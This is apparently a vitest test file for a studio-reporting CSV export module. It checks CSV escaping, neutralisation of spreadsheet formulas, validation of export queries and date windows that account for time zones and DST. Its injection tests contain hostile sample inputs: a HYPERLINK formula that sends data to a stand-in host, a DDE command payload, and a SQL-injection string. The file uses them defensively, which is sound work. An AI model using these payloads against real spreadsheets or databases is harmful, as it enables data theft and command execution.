import { describe, expect, it } from "vitest";
import { csvCell, exportQuerySchema, monthlyWindow, neutralizeFormula, resolveExportRange, toCsv, weeklyWindow } from "@/modules/reporting/exports";

describe("CSV escaping", () => {
  it("leaves plain text, empty and null cells alone", () => {
    expect(csvCell("Studio A")).toBe("Studio A");
    expect(csvCell("")).toBe("");
    expect(csvCell(null)).toBe("");
    expect(csvCell(undefined)).toBe("");
  });

  it("quotes cells with commas, quotes and line breaks, doubling embedded quotes", () => {
    expect(csvCell("a,b")).toBe('"a,b"');
    expect(csvCell('say "hi"')).toBe('"say ""hi"""');
    expect(csvCell("line1\nline2")).toBe('"line1\nline2"');
    expect(csvCell("line1\r\nline2")).toBe('"line1\r\nline2"');
  });

  it("writes numbers, booleans and dates as data, not text", () => {
    expect(csvCell(42)).toBe("42");
    expect(csvCell(-1250)).toBe("-1250"); // a negative number is NOT a formula: it must stay numeric
    expect(csvCell(0.5)).toBe("0.5");
    expect(csvCell(Number.NaN)).toBe("");
    expect(csvCell(Number.POSITIVE_INFINITY)).toBe("");
    expect(csvCell(true)).toBe("true");
    expect(csvCell(false)).toBe("false");
    expect(csvCell(new Date("2026-03-11T16:00:00Z"))).toBe("2026-03-11T16:00:00.000Z");
    expect(csvCell(new Date("not a date"))).toBe("");
  });
});

describe("spreadsheet formula injection", () => {
  it.each(["=SUM(A1:A9)", "+1+1", "-2+3", "@SUM(A1)", "\tcmd", "\rcmd"])("neutralises a cell starting with %j", (s) => {
    const out = neutralizeFormula(s);
    expect(out.startsWith("'")).toBe(true);
    expect(out).toBe(`'${s}`);
  });

  it("neutralises dangerous strings end to end, including the HYPERLINK exfiltration pattern", () => {
    const evil = '=HYPERLINK("http://evil.test/?x="&A1,"click")';
    const cell = csvCell(evil);
    expect(cell).toBe(`"'=HYPERLINK(""http://evil.test/?x=""&A1,""click"")"`);
    expect(cell.startsWith('"\'=')).toBe(true);
  });

  it("applies to a CR-leading cell AFTER deciding it needs quotes", () => {
    expect(csvCell("\r=1+1")).toBe('"\'\r=1+1"');
  });

  it("does not touch strings whose dangerous character is not first, or that merely look numeric", () => {
    expect(neutralizeFormula("a=b")).toBe("a=b");
    expect(neutralizeFormula("Sam-Lee")).toBe("Sam-Lee");
    expect(neutralizeFormula("2026-03-11")).toBe("2026-03-11");
    expect(neutralizeFormula("")).toBe("");
  });

  it("neutralises a hostile first name in a full document and keeps the structure intact", () => {
    const csv = toCsv(["member_id", "first_name"], [["m1", "=cmd|' /C calc'!A0"], ["m2", "Ana"]]);
    const lines = csv.trimEnd().split("\r\n");
    expect(lines).toHaveLength(3);
    expect(lines[1]).toBe("m1,'=cmd|' /C calc'!A0");
    expect(lines[2]).toBe("m2,Ana");
  });

  it("neutralises header cells too", () => {
    expect(toCsv(["=bad", "ok"], []).split("\r\n")[0]).toBe("'=bad,ok");
  });
});

describe("toCsv", () => {
  it("emits CRLF line endings, a header row and a trailing CRLF", () => {
    expect(toCsv(["a", "b"], [[1, "x"], [2, "y,z"]])).toBe('a,b\r\n1,x\r\n2,"y,z"\r\n');
  });
  it("an empty result is still a valid document with just the header", () => {
    expect(toCsv(["a", "b"], [])).toBe("a,b\r\n");
  });
});

describe("export query validation", () => {
  it("accepts a preset range, an explicit date range and an optional studio", () => {
    expect(exportQuerySchema.safeParse({ range: "28" }).success).toBe(true);
    expect(exportQuerySchema.safeParse({ from: "2026-03-01", to: "2026-03-11" }).success).toBe(true);
    expect(exportQuerySchema.safeParse({ studio: "6f1d4e0a-3b3c-4b57-9d6a-0c1f6a0e2b11" }).success).toBe(true);
    expect(exportQuerySchema.safeParse({}).success).toBe(true);
  });
  it("treats empty strings as absent (a blank form field)", () => {
    expect(exportQuerySchema.parse({ range: "", studio: "", from: "", to: "" })).toEqual({});
  });
  it("rejects malformed values and half-given date ranges", () => {
    expect(exportQuerySchema.safeParse({ range: "30" }).success).toBe(false);
    expect(exportQuerySchema.safeParse({ studio: "not-a-uuid" }).success).toBe(false);
    expect(exportQuerySchema.safeParse({ from: "2026-13-40", to: "2026-03-11" }).success).toBe(false);
    expect(exportQuerySchema.safeParse({ from: "2026-03-01" }).success).toBe(false);
    expect(exportQuerySchema.safeParse({ studio: "' or 1=1 --" }).success).toBe(false);
  });
});

describe("export range resolution", () => {
  const now = new Date("2026-03-11T16:00:00Z");
  const tz = "America/Chicago";

  it("defaults to the last 28 days ending now", () => {
    const r = resolveExportRange({}, now, tz);
    if ("error" in r) throw new Error(r.error);
    expect(r.to).toEqual(now);
    expect((r.to.getTime() - r.from.getTime()) / 86_400_000).toBe(28);
  });

  it("explicit dates are inclusive local days: to is the start of the NEXT local day", () => {
    const r = resolveExportRange({ from: "2026-03-01", to: "2026-03-01" }, now, tz);
    if ("error" in r) throw new Error(r.error);
    expect(r.from.toISOString()).toBe("2026-03-01T06:00:00.000Z"); // CST, UTC-6
    expect(r.to.toISOString()).toBe("2026-03-02T06:00:00.000Z");
  });

  it("rejects an inverted or over-long range", () => {
    expect(resolveExportRange({ from: "2026-03-11", to: "2026-03-01" }, now, tz)).toHaveProperty("error");
    expect(resolveExportRange({ from: "2024-01-01", to: "2026-03-01" }, now, tz)).toHaveProperty("error");
  });
});

describe("management report windows", () => {
  const tz = "America/Chicago";
  const now = new Date("2026-03-11T16:00:00Z"); // Wednesday 11:00 CDT

  it("a week is seven local days ending on the chosen date, defaulting to today and flagged partial", () => {
    const w = weeklyWindow(undefined, now, tz);
    if ("error" in w) throw new Error(w.error);
    expect([w.startDate, w.endDate]).toEqual(["2026-03-05", "2026-03-11"]);
    expect(w.partial).toBe(true);
    expect((w.to.getTime() - w.from.getTime()) / 3_600_000).toBe(7 * 24 - 1); // US DST began on 2026-03-08: a calendar week is 167 h
  });

  it("a finished week is not partial; a week spanning the DST change is still 7 calendar days", () => {
    const done = weeklyWindow("2026-03-01", now, tz);
    if ("error" in done) throw new Error(done.error);
    expect(done.partial).toBe(false);
    const dst = weeklyWindow("2026-03-10", now, tz); // 2026-03-04..10 crosses US DST on 03-08
    if ("error" in dst) throw new Error(dst.error);
    expect([dst.startDate, dst.endDate]).toEqual(["2026-03-04", "2026-03-10"]);
    expect((dst.to.getTime() - dst.from.getTime()) / 3_600_000).toBe(7 * 24 - 1);
  });

  it("a month is the whole local calendar month, current month partial", () => {
    const m = monthlyWindow("2026-02", now, tz);
    if ("error" in m) throw new Error(m.error);
    expect([m.startDate, m.endDate, m.partial]).toEqual(["2026-02-01", "2026-02-28", false]);
    const cur = monthlyWindow(undefined, now, tz);
    if ("error" in cur) throw new Error(cur.error);
    expect([cur.startDate, cur.endDate, cur.partial]).toEqual(["2026-03-01", "2026-03-31", true]);
    const dec = monthlyWindow("2025-12", now, tz);
    if ("error" in dec) throw new Error(dec.error);
    expect(dec.endDate).toBe("2025-12-31");
  });

  it("rejects malformed and future periods", () => {
    for (const bad of ["2026-3-1", "yesterday", "2026-02-30", "2027-01-01"]) expect(weeklyWindow(bad, now, tz)).toHaveProperty("error");
    for (const bad of ["2026-13", "2026-3", "march", "2027-01"]) expect(monthlyWindow(bad, now, tz)).toHaveProperty("error");
  });
});
